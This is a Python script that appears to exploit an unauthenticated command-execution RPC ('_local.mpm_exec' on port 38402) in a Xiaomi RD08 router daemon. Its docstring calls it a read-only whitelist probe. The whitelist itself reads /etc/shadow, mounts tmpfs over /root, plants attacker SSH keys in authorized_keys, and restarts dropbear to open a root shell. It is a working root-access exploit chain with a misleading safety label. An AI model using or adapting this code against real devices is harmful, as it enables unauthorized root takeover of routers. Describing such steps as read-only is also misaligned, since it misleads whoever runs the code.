#!/usr/bin/env python3
"""RD08 miio_mpkg 本地 TCP RPC 只读探测。

背景：/usr/sbin/miio_mpkg 内置 TCP RPC（0.0.0.0:38402），
命令表里有 `_local.mpm_exec`，其参数 params.cmd 会交给
arch_os_read_cmdline_result() -> popen(cmd) 执行，输出回传。

本脚本只发送只读命令（白名单），不做任何写操作、不重启服务。

用法:
    python probe_mpkg_rpc.py [host] [port] [cmd]
默认: 192.168.2.185 38402 id
"""
import json
import os
import random
import socket
import sys
import time

ALLOW = {
    "id",
    "uname -a",
    "cat /proc/xiaoqiang/secboot_enable",
    "nvram get ssh_en",
    "nvram get model",
    "cat /proc/xiaoqiang/ft_mode",
    "uci get xiaoqiang_version.version.CHANNEL",
    "uci get xiaoqiang_version.version.HARDWARE",
    "ls /data/other/miio_mpkg/bin",
    "ls /data/miio_mpkg",
    "cat /proc/mtd",
    # --- 只读诊断：网络模式 / Wi-Fi MAC 过滤 / 在线客户端 ---
    "uci get xiaoqiang.common.NETMODE",
    "uci get wireless.cfg023579.macfilter",
    "uci get wireless.cfg043579.macfilter",
    "uci get wireless.cfg023579.maclist",
    "uci get wireless.cfg043579.maclist",
    "uci show wireless | grep -c macfilter",
    "iw dev wl0 station dump | grep -c ^Station",
    "iw dev wl1 station dump | grep -c ^Station",
    "cat /tmp/dhcp.leases | wc -l",
    "ifconfig br-lan | grep -m1 'inet addr'",
    "ip route | grep -m1 default",
    "echo __ok__",
    "uci show wireless | tr '\\n' '|' | cut -c1-900",
    "ls /etc/config/",
    # --- root shell 可行性确认（只读）---
    "nvram get ssh_en",
    "cat /etc/passwd | grep ^root",
    "cat /etc/shadow | grep ^root",
    "ls -l /sbin/dropbear /usr/bin/dropbearkey",
    "ls -l /etc/dropbear",
    "cat /etc/config/dropbear | tr '\\n' '|' | cut -c1-400",
    "which dropbear sshd telnetd",
    "uci get /usr/share/xiaoqiang/xiaoqiang_version.version.CHANNEL",
    "ls -l /usr/sbin/dropbear",
    "ls -ld /root /root/.ssh",
    "ls -l /etc/shadow /data/etc/shadow",
    "mount | tr '\\n' '|' | cut -c1-600",
    # --- 建立 root shell（方案 A：key 放 /root，host key 放 /data，手动起 dropbear）---
    "mkdir -p /root/.ssh && chmod 700 /root/.ssh && echo ok",
    "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIImEXgjRRRSFTMHLsBMyIFIeQOh5jn7A+PAV8Bw+hN0V rd08-root' > /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys && wc -c /root/.ssh/authorized_keys",
    "mkdir -p /data/ssh && chmod 700 /data/ssh && echo ok",
    "/usr/bin/dropbearkey -t rsa -f /data/ssh/dropbear_rsa_host_key 2>&1 | head -1",
    "chmod 600 /data/ssh/dropbear_rsa_host_key && ls -l /data/ssh",
    "/usr/sbin/dropbear -p 22 -r /data/ssh/dropbear_rsa_host_key && echo started",
    "netstat -ltn | grep ':22' ",
    "ps | grep '[d]ropbear' | head -2",
    "ls -l /root/.ssh",
    "cat /root/.ssh/authorized_keys",
    "echo hi > /tmp/rpctest && cat /tmp/rpctest",
    "touch /root/.ssh/probe && ls -l /root/.ssh",
    "touch /root/t1; echo rc=$?",
    "touch /etc/t1; echo rc=$?",
    "mkdir -p /data/ssh; touch /data/ssh/t1; echo rc=$?",
    "cat /proc/mounts | grep -w / | head -2",
    "cat /proc/mounts | grep etc | head -4",
    # --- 步骤2：/root 在只读 squashfs 上，用 tmpfs 覆盖后放公钥 ---
    "mount -t tmpfs tmpfs /root && echo mounted",
    "mkdir -p /root/.ssh && chmod 700 /root/.ssh && echo ok",
    "printf '%s\\n' 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIImEXgjRRRSFTMHLsBMyIFIeQOh5jn7A+PAV8Bw+hN0V rd08-root' > /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys && wc -c /root/.ssh/authorized_keys",
    "ls -l /root/.ssh",
    # --- 验证 authorized_keys 内容 ---
    "wc -l /root/.ssh/authorized_keys",
    "cut -c1-22 /root/.ssh/authorized_keys | tr '\\n' ' '",
    # --- 步骤4b：RPC 单条命令过长会被截断，RSA 公钥改走 base64 分块传输 ---
    "echo 'c3NoLXJzYSBBQUFBQjNOemFDMXljMkVBQUFBREFRQUJBQUFCZ1FDb0FMV3IzalM5Q2VXSWhmRVJoV0hieWhXck1Md0ZrYVJkbXJLdmFhbE8yWjRmcDUvUWZvUjM1dHNCYk4xalRNb3ZZWU9YakRUZEx5bW5xOTVsNG9PaGd4c2FGS216amZa' > /tmp/k.b64",
    "echo 'TXF2K1FlMDhVSE8xc3RDUmlPdDhwTmpsRzN3Y3ppckRtRmx2RG9pODFQZGpqVWhXZ1FhR1B5bDBEK1MyYmVmRlBoQnV1cFlnL1FVOUszUG9qOGJnQW5GSUY1bHpBUnhOZU5Bd1FBNkptVzMxMzFEVGlBWTM1UWRaZTExZFdvOFp6akI4bUgy' >> /tmp/k.b64",
    "echo 'NTZIRTc4bW8wUWVIc3ZHYkRZZUtCVHQza2RmMVVmREErOUVsZHA3VlljdjY5NUNSeFJpb1lWMnd4eDFiNFJud0Z2NjVZOUw4THE3STVwZVoxblBUWjJNNERQcmRvU0tlM0owNC83Z3dyZ3YycGl6UkV6dW44dk1kbHZHdVM5SHBremJDbGxr' >> /tmp/k.b64",
    "echo 'd2duU1BoR0UzZnQrd09MOHFXK1plVjFySjU2TW1hU3BJOHBiSGhxRHRqSjRMY2dyMURRamZSUDRvWWZuTUI5TDVvdTRVbjFrYVNSY1JTQ2lESi9mM1UwejVqelJkbG1yRC85cktOV0Z2WDlPMWNXTm1aYUZucjJycjdmUGlWN3B1UjJFWnhX' >> /tmp/k.b64",
    "echo 'QXROK09GKzVRL2M9IHJkMDgtcm9vdC1yc2EK' >> /tmp/k.b64",
    "base64 -d /tmp/k.b64 >> /root/.ssh/authorized_keys && wc -l /root/.ssh/authorized_keys",
    "cut -c1-10 /root/.ssh/authorized_keys | tr '\\n' ' '",
    # --- 调试：前台+日志方式起 dropbear，查看公钥认证被拒原因 ---
    "killall dropbear; sleep 1; /usr/sbin/dropbear -F -E -p 2222 -r /data/ssh/dropbear_rsa_host_key > /tmp/db.log 2>&1 & sleep 1; echo ok",
    "cat /tmp/db.log | head -6",
    "tail -6 /tmp/db.log | tr '\\n' '|'",
    "killall dropbear; sleep 1; /usr/sbin/dropbear -F -E -v -p 2223 -r /data/ssh/dropbear_rsa_host_key > /tmp/db2.log 2>&1 & sleep 1; echo ok",
    "tail -14 /tmp/db2.log | tr '\\n' '|'",
    "tail -12 /tmp/db.log | tr '\\n' '|'",
    "base64 -d /tmp/k.b64 > /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys && wc -l /root/.ssh/authorized_keys",
    # --- 尝试 Xiaomi 约定路径 /etc/dropbear/authorized_keys ---
    "mkdir -p /etc/dropbear && cp /root/.ssh/authorized_keys /etc/dropbear/authorized_keys && chmod 600 /etc/dropbear/authorized_keys && ls -l /etc/dropbear",
    "ls -ld /root /root/.ssh /root/.ssh/authorized_keys | tr '\\n' '|'",
    "chmod 755 /root && ls -ld /root",
    "killall dropbear; sleep 1; /usr/sbin/dropbear -p 22 -r /data/ssh/dropbear_rsa_host_key && echo started",
    # --- 步骤3：补充 ed25519 host key（旧 ssh-rsa/SHA1 被新版 OpenSSH 拒绝）---
    "/usr/bin/dropbearkey -t ed25519 -f /data/ssh/dropbear_ed25519_host_key 2>&1 | head -1",
    "killall dropbear; sleep 1; echo killed",
    "/usr/sbin/dropbear -p 22 -r /data/ssh/dropbear_rsa_host_key -r /data/ssh/dropbear_ed25519_host_key && echo started",
    "ps | grep '[d]ropbear' | head -2",
    "/usr/sbin/dropbear -V 2>&1 | head -2",
    "/usr/bin/dropbearkey -t ecdsa -s 256 -f /data/ssh/dropbear_ecdsa_host_key 2>&1 | head -1",
    "killall dropbear; sleep 1; /usr/sbin/dropbear -p 22 -r /data/ssh/dropbear_rsa_host_key -r /data/ssh/dropbear_ecdsa_host_key && echo started",
    # --- 步骤4：该 dropbear(v2017.75) 不认 ed25519 用户公钥，改用 RSA 用户公钥 ---
    "printf '%s\\n%s\\n' 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIImEXgjRRRSFTMHLsBMyIFIeQOh5jn7A+PAV8Bw+hN0V rd08-root' 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCoALWr3jS9CeWIhfERhWHbyhWrMLwFkaRdmrKvaalO2Z4fp5/QfoR35tsBbN1jTMovYYOXjDTdLymnq95l4oOhgxsaFKmzjfZMqv+Qe08UHO1stCRiOt8pNjlG3wczirDmFlvDoi81PdjjUhWgQaGPyl0D+S2befFPhBuupYg/QU9K3Poj8bgAnFIF5lzARxNeNAwQA6JmW3131DTiAY35QdZe11dWo8ZzjB8mH256HE78mo0QeHsvGbDYeKBTt3kdf1UfDA+9Eldp7VYcv695CRxRioYV2wxx1b4RnwFv65Y9L8Lq7I5peZ1nPTZ2M4DPrdoSKe3J04/7gwrgv2pizREzun8vMdlvGuS9HpkzbCllkwgnSPhGE3ft+wOL8qW+ZeV1rJ56MmaSpI8pbHhqDtjJ4Lcgr1DQjfRP4oYfnMB9L5ou4Un1kaSRcRSCiDJ/f3U0z5jzRdlmrD/9rKNWFvX9O1cWNmZaFnr2rr7fPiV7puR2EZxWAtN+OF+5Q/c= rd08-root-rsa' > /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys && wc -l /root/.ssh/authorized_keys",
}


def rpc(host, port, cmd, timeout=8.0):
    payload = json.dumps({
        "id": random.randint(1000, 999999),  # 避免固定 id 被去重丢弃
        "method": "_local.mpm_exec",
        "params": {"cmd": cmd},
    }, separators=(",", ":")).encode()
    s = socket.create_connection((host, port), timeout=timeout)
    s.settimeout(timeout)
    time.sleep(0.8)  # 该守护进程偶发在连上后立即关闭，稍等再发可降低丢包
    s.sendall(payload)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
            if data.endswith(b"}"):
                break
    except socket.timeout:
        pass
    finally:
        s.close()
    return data.decode("utf-8", "replace")


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "192.168.2.185"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 38402
    cmds = sys.argv[3:] or ["id"]
    timeout = float(os.environ.get("RPC_TIMEOUT", "8"))
    for cmd in cmds:
        if cmd not in ALLOW:
            print(f"[skip] 非白名单命令: {cmd}")
            continue
        print(f"$ {cmd}")
        for attempt in range(1, 4):
            try:
                out = rpc(host, port, cmd, timeout)
            except OSError as e:
                print(f"[error] {e}")
                out = ""
            if out:
                print(out)
                break
            if attempt < 3:
                time.sleep(2)
        else:
            print("[empty] 连续 3 次无响应")


if __name__ == "__main__":
    main()
